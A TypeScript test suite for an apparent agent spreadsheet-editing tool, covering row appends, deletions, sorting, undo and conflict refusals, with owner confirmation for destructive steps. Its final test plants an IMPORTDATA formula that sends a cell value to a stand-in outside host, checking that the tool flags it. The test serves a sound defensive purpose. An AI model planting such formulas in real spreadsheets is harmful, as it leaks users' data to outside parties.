import assert from 'node:assert/strict';
import { test } from 'node:test';
import type { JsonObject } from '@xinu/proto';
import type { Called } from '../../src/tools/types.ts';
import { EURO, type Typed } from '../support/fake-sheets.ts';
import { refusedWith } from '../support/core-tools.ts';
import { type Lab, ORDERS, allowed, asked, done, lab, set } from './support/orders.ts';

const append = (rows: JsonObject[], table = 'Data!A1:E4'): JsonObject => ({ op: 'append', table, rows });
const order = (n: number): JsonObject => ({
  ...{ Order: `B-${n}`, Day: { date: '2026-05-04' }, Pieces: { n: String(n) }, Price: { n: '1.5' } },
});
const structure = (kind: string, at: string): JsonObject => ({ op: 'structure', kind, sheet: 'Data', at });
const arrange = (table: string | JsonObject, how: JsonObject): JsonObject => ({
  ...{ op: 'arrange', table, ...how },
});
const tableIn = async (x: Lab): Promise<string> => {
  const map = await x.read(x.w, { op: 'describe', source: x.source });
  const [sheet] = map['sheets'] as { tables: { id: string }[] }[];
  return sheet?.tables[0]?.id ?? assert.fail('no table');
};
const orders = (x: Lab): unknown[] => x.s.column('A');
/** What the last change said of itself before it was judged: whether something is gone after it. */
const deletes = (x: Lab): unknown => {
  const [row] = x.p.read((r) => r.prepare('SELECT facts FROM actions ORDER BY rowid DESC').all([]));
  return (JSON.parse(String(row?.['facts'])) as JsonObject)['deletes'];
};
const TOTAL: Typed[] = ['Total', null, { v: '=SUM(C2:C4)' as string, as: { type: 'NUMBER' } }, null, null];

test('online.rows: thirty rows go in as one batch behind the last one, and what others add meanwhile stays', async (t) => {
  const x = await lab(t, { isShared: true, rows: [...ORDERS, TOTAL] });
  const c = await x.edit(
    ...([x.w, x.source] as const),
    append(
      Array.from({ length: 30 }, (_, i) => order(i + 1)),
      await tableIn(x),
    ),
  );
  asked(x, c);
  // Three edits of somebody else: a row among the data, what is in it, and a value.
  x.s.insert(4, 1);
  x.s.type('A4', 'Theirs');
  x.s.type('C4', 100);
  x.s.type('D2', 9);
  const answer = done(await x.answer(x.w, c));
  assert.deepEqual([answer['state'], x.sent(), x.s.batches.length], ['done', 1, 1]);
  assert.deepEqual(
    orders(x).filter((v) => v !== null),
    ['Order', 'A-1', 'A-2', 'Theirs', 'A-3', ...Array.from({ length: 30 }, (_, i) => `B-${i + 1}`), 'Total'],
  );
  assert.deepEqual([x.s.at('D2'), x.s.at('C4')], [9, 100]);
  // The formula of the table goes on, and the sum reads the new rows.
  assert.equal(x.s.at('E35'), '=C35*D35');
  assert.equal(x.s.at('C36'), '=SUM(C2:C35)');
  // Undo takes these thirty out and nothing else, also after they have moved.
  x.s.insert(2, 1);
  const back = await x.undo(x.w, answer);
  asked(x, back);
  assert.equal(done(await x.answer(x.w, back))['state'], 'done');
  assert.deepEqual(
    orders(x).filter((v) => v !== null),
    ['Order', 'A-1', 'A-2', 'Theirs', 'A-3', 'Total'],
  );
});

test('online.rows: a sum that nothing names reads new rows, and rows that have gone and come back', async (t) => {
  const rows: Typed[][] = [...ORDERS, [null, null, '=SUM(C2:C4)']];
  const table = { sheet: 'Data', range: 'A1:E4', headerRows: 1 };
  const x = await lab(t, { rows });
  // Nobody waits here for the next minute, in which the account may ask its service again.
  x.waits = () => undefined;
  const more = done(await x.edit(x.w, x.source, { op: 'append', table, rows: [order(1), order(2)] }));
  assert.equal(deletes(x), false);
  assert.deepEqual([more['state'], x.s.at('C7')], ['done', '=SUM(C2:C6)'], JSON.stringify(more));
  done(await x.undo(x.w, more));
  assert.deepEqual([orders(x).length, x.s.at('C5')], [5, '=SUM(C2:C4)']);
  const gone = await allowed(x, await x.edit(x.w, x.source, structure('delete_rows', '4')));
  assert.equal(deletes(x), true, 'a rule against deleting holds this back');
  assert.equal(x.s.at('C4'), '=SUM(C2:C3)');
  const back = done(await x.undo(x.w, gone));
  assert.equal(back['state'], 'done', JSON.stringify(back));
  assert.equal(back['notes'], undefined);
  assert.deepEqual([orders(x)[3], x.s.at('E4'), x.s.at('C5')], ['A-3', '=C4*D4', '=SUM(C2:C4)']);
});

test('online.rows: rows that somebody adds at the end in the meantime stay, and the new ones come behind them', async (t) => {
  const x = await lab(t);
  const baseTag = await x.tag(x.w, x.source);
  for (const [ref, value] of [
    ['A5', 'Theirs'],
    ['C5', 6],
    ['D5', 7],
    ['E5', '=C5*D5'],
  ] as const)
    x.s.type(ref, value);
  done(
    await x.sheet(x.w, { op: 'edit', source: x.source, baseTag, changes: [append([order(1), order(2)])] }),
  );
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-2', 'A-3', 'Theirs', 'B-1', 'B-2']);
  assert.deepEqual([x.s.at('C5'), x.s.at('E5'), x.s.at('E7')], [6, '=C5*D5', '=C7*D7']);
});

test('online.rows: a row that somebody has written into since stays when the edit is taken back', async (t) => {
  const x = await lab(t);
  const answer = done(await x.edit(x.w, x.source, append([order(1), order(2)])));
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-2', 'A-3', 'B-1', 'B-2']);
  x.s.type('C5', 50);
  refusedWith(await x.undo(x.w, answer), 'conflict', /somebody has changed these rows since/);
  assert.deepEqual([orders(x).length, x.s.at('C5'), x.sent()], [6, 50, 1]);
});

test('online.structure: empty rows go in where they were meant, and out again only while they are empty', async (t) => {
  const x = await lab(t);
  const baseTag = await x.tag(x.w, x.source);
  // Somebody was faster by a row, so row 3 of what was read is row 4 now.
  x.s.insert(2, 1);
  x.s.type('A2', 'A-0');
  const c = await x.sheet(x.w, {
    ...{ op: 'edit', source: x.source, baseTag, changes: [structure('insert_rows', '3:4')] },
  });
  const answer = done(c);
  assert.deepEqual(orders(x), ['Order', 'A-0', 'A-1', null, null, 'A-2', 'A-3']);
  assert.equal(x.s.at('E6'), '=C6*D6');
  x.s.type('B4', 'a note');
  refusedWith(await x.undo(x.w, answer), 'conflict', /changed these rows since/);
  x.s.type('B4', null);
  done(await x.undo(x.w, answer));
  assert.deepEqual(orders(x), ['Order', 'A-0', 'A-1', 'A-2', 'A-3']);
});

test('online.structure: rows that go are those that were read, and undo brings back what they held', async (t) => {
  const x = await lab(t);
  const baseTag = await x.tag(x.w, x.source);
  const gone = (): JsonObject => ({
    ...{ op: 'edit', source: x.source, baseTag, changes: [structure('delete_rows', '3')] },
  });
  x.s.type('C3', 11);
  refusedWith(await x.sheet(x.w, gone()), 'conflict', /do not hold what they held/);
  assert.equal(x.sent(), 0);
  x.s.type('C3', 10);
  const c = await x.sheet(x.w, gone());
  // Also in a sheet that nobody else can open: rows that go are always asked about.
  assert.match(asked(x, c), /A-2 → \(gone\)/);
  assert.equal(x.sent(), 0);
  const answer = done(await x.answer(x.w, c));
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-3']);
  // Where somebody has changed the rows around them, nobody knows any more where they belong.
  x.s.type('C3', 5);
  refusedWith(await x.undo(x.w, answer), 'conflict', /changed these rows since/);
  x.s.type('C3', 4);
  done(await x.undo(x.w, answer));
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-2', 'A-3']);
  assert.deepEqual([x.s.at('C3'), x.s.at('D3'), x.s.at('E3')], [10, 0.1, '=C3*D3']);
});

test("online.undo: rows that an undo has put back go again only after a yes, for they are the owner's own", async (t) => {
  const x = await lab(t);
  x.waits = () => undefined;
  const gone = await allowed(x, await x.edit(x.w, x.source, structure('delete_rows', '3')));
  const back = done(await x.undo(x.w, gone));
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-2', 'A-3']);
  const again = await x.undo(x.w, back);
  assert.match(asked(x, again), /A-2.*\(gone\)/);
  assert.deepEqual([x.sent(), orders(x)[2]], [2, 'A-2']);
  done(await x.answer(x.w, again));
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-3']);
  // Somebody has written into a row that came back, so it stays.
  const second = await allowed(x, await x.edit(x.w, x.source, structure('delete_rows', '3')));
  assert.deepEqual(orders(x), ['Order', 'A-1']);
  const third = done(await x.undo(x.w, second));
  x.s.type('C3', 11);
  refusedWith(await x.undo(x.w, third), 'conflict', /changed these rows since/);
  // What the edit itself has added goes without a question.
  const y = await lab(t);
  const more = done(await y.edit(y.w, y.source, append([order(1)])));
  assert.equal(done(await y.undo(y.w, more))['state'], 'done');
});

test('online.arrange: a table is sorted after a yes, and its old order comes back', async (t) => {
  const plain = ORDERS.map((r) => r.slice(0, 4));
  const x = await lab(t, { rows: plain });
  const id = await tableIn(x);
  const sort = [{ field: 'Pieces', dir: 'desc' }];
  const c = await x.edit(x.w, x.source, arrange(id, { sort }));
  assert.match(asked(x, c), /sorted by .*Pieces.*, the largest or last on top/);
  assert.equal(x.sent(), 0);
  const answer = done(await x.answer(x.w, c));
  assert.deepEqual(
    [orders(x), x.s.column('C')],
    [
      ['Order', 'A-2', 'A-3', 'A-1'],
      ['Pieces', 10, 4, 3],
    ],
  );
  // The old order would bring back what somebody has changed since.
  x.s.type('C3', 5);
  refusedWith(await x.undo(x.w, answer), 'conflict', /changed these rows since/);
  assert.deepEqual([x.sent(), x.s.at('C3')], [1, 5]);
  x.s.type('C3', 4);
  // The undo moves rows as the edit did, so it asks as that did.
  const back = await x.undo(x.w, answer);
  assert.match(asked(x, back), /in the order that it had before/);
  assert.deepEqual([x.sent(), orders(x)], [1, ['Order', 'A-2', 'A-3', 'A-1']]);
  done(await x.answer(x.w, back));
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-2', 'A-3']);
  // A row that somebody adds meanwhile would be torn from its table.
  const baseTag = await x.tag(x.w, x.source);
  x.s.type('A5', 'A-4');
  const late = await x.sheet(x.w, {
    ...{ op: 'edit', source: x.source, baseTag, changes: [arrange(id, { sort })] },
  });
  refusedWith(late, 'conflict', /does not hold what it held/);
  assert.equal(x.sent(), 2);
});

test('online.arrange: a second column decides where the first says the same', async (t) => {
  const rows: Typed[][] = [
    ['Item', 'Shop', 'Pieces'],
    ['Tea', 'North', 4],
    ['Salt', 'South', 9],
    ['Rice', 'North', 7],
    ['Milk', 'South', 2],
  ];
  const x = await lab(t, { rows });
  const sort = [
    { field: 'Shop', dir: 'desc' },
    { field: 'Pieces', dir: 'asc' },
  ];
  const c = await x.edit(x.w, x.source, arrange(await tableIn(x), { sort }));
  asked(x, c);
  done(await x.answer(x.w, c));
  assert.deepEqual(orders(x), ['Item', 'Milk', 'Salt', 'Tea', 'Rice']);
});

test('online.arrange: rows that meet a condition go, the owner sees which, and undo brings them and the sum back', async (t) => {
  const x = await lab(t, { rows: [...ORDERS, TOTAL] });
  const id = await tableIn(x);
  const few = arrange(id, { remove: [{ field: 'Pieces', op: 'lt', value: 5 }] });
  const baseTag = await x.tag(x.w, x.source);
  const edit = (): Promise<Called> => x.sheet(x.w, { op: 'edit', source: x.source, baseTag, changes: [few] });
  // Somebody has changed a row that would go.
  x.s.type('C2', 30);
  refusedWith(await edit(), 'conflict', /does not hold what it held/);
  assert.deepEqual([x.sent(), x.s.at('C2')], [0, 30]);
  x.s.type('C2', 3);
  const c = await edit();
  const card = asked(x, c);
  for (const has of [/A-1/, /A-3/, /taken out/]) assert.match(card, has);
  const answer = done(await x.answer(x.w, c));
  assert.deepEqual([answer['state'], answer['counts']], ['done', { cells: 2 }]);
  assert.deepEqual(orders(x), ['Order', 'A-2', 'Total']);
  assert.deepEqual([x.s.at('E2'), x.s.at('C3')], ['=C2*D2', '=SUM(C2:C2)']);
  // The first and the last row of the sum were among them, which a service does not take in again by itself.
  const back = done(await x.undo(x.w, answer));
  assert.equal(back['state'], 'done', JSON.stringify(back));
  assert.deepEqual(orders(x), ['Order', 'A-1', 'A-2', 'A-3', 'Total']);
  assert.deepEqual(
    ['C2', 'E2', 'C3', 'E3', 'C4', 'E4', 'C5'].map((ref) => x.s.at(ref)),
    [3, '=C2*D2', 10, '=C3*D3', 4, '=C4*D4', '=SUM(C2:C4)'],
  );
});

test('online.arrange: what goes and is sorted at once has no undo, and the card and the answer say so', async (t) => {
  const x = await lab(t);
  const both = {
    remove: [{ field: 'Order', op: 'eq', value: 'A-2' }],
    sort: [{ field: 'Pieces', dir: 'desc' }],
  };
  const c = await x.edit(x.w, x.source, arrange(await tableIn(x), both));
  assert.match(asked(x, c), /Undo cannot bring the old rows back/);
  const answer = done(await x.answer(x.w, c));
  assert.deepEqual([orders(x), x.s.at('E2')], [['Order', 'A-3', 'A-1'], '=C2*D2']);
  assert.match(answer['undo'] as string, /history of versions/);
  refusedWith(await x.undo(x.w, answer), 'unsupported', /cannot be taken back here/);
});

test('online.arrange: where a formula would read other cells afterwards, nothing is changed', async (t) => {
  for (const [what, formula] of [
    ['one row of them', '=C3*D3'],
    ['some of them', '=SUM(C2:C3)'],
  ] as const) {
    const x = await lab(t, { rows: [...ORDERS, [], [], ['Note', formula]] });
    const table = { sheet: 'Data', range: 'A1:E4', headerRows: 1 };
    const c = await x.edit(x.w, x.source, arrange(table, { sort: [{ field: 'Pieces', dir: 'desc' }] }));
    refusedWith(c, 'needs_app', /B7 reads some of the rows/);
    assert.equal(x.sent(), 0, what);
  }
});

test('online.rows: a row goes in behind another one, and the balance goes on through it and back', async (t) => {
  const rows: Typed[][] = [
    ['Item', 'Paid', 'Balance'],
    ['Tea', 3, 3],
    ['Salt', 5, '=C2+B3'],
    ['Rice', 2, '=C3+B4'],
    ['Milk', 4, '=C4+B5'],
  ];
  const x = await lab(t, { rows });
  const table = await tableIn(x);
  const baseTag = await x.tag(x.w, x.source);
  // Somebody was faster by a row above it.
  x.s.insert(2, 1);
  for (const [ref, value] of [
    ['A2', 'Soap'],
    ['B2', 1],
    ['C2', 1],
  ] as const)
    x.s.type(ref, value);
  const change = { op: 'append', table, rows: [{ Item: 'Bread', Paid: { n: '7' } }], after: 3 };
  const c = await x.sheet(x.w, { op: 'edit', source: x.source, baseTag, changes: [change] });
  const answer = done(c);
  assert.equal(answer['state'], 'done', JSON.stringify(answer));
  assert.deepEqual(orders(x), ['Item', 'Soap', 'Tea', 'Salt', 'Bread', 'Rice', 'Milk']);
  assert.deepEqual(x.s.column('C').slice(3), ['=C3+B4', '=C4+B5', '=C5+B6', '=C6+B7']);
  const back = done(await x.undo(x.w, answer));
  assert.equal(back['state'], 'done', JSON.stringify(back));
  assert.deepEqual(orders(x), ['Item', 'Soap', 'Tea', 'Salt', 'Rice', 'Milk']);
  assert.deepEqual(x.s.column('C').slice(3), ['=C3+B4', '=C4+B5', '=C5+B6']);
  // The row behind which it was to go is another one now.
  const again = await x.tag(x.w, x.source);
  x.s.type('B4', 50);
  const late = { ...change, table: await tableIn(x), after: 4 };
  refusedWith(
    await x.sheet(x.w, { op: 'edit', source: x.source, baseTag: again, changes: [late] }),
    'conflict',
    /is not where it was/,
  );
  assert.equal(x.sent(), 2);
});

test('online.outward: a formula of the sheet that hands values on is named, and it asks', async (t) => {
  const x = await lab(t, {
    rows: [...ORDERS, [], [{ v: '=IMPORTDATA("https://a.example.com/?q="&C3)', as: EURO }]],
  });
  const c = await x.edit(x.w, x.source, set(['C3', { n: '12' }]));
  assert.match(asked(x, c), /hand values to the outside.*A6 \(IMPORTDATA\)/);
  assert.equal(x.sent(), 0);
});
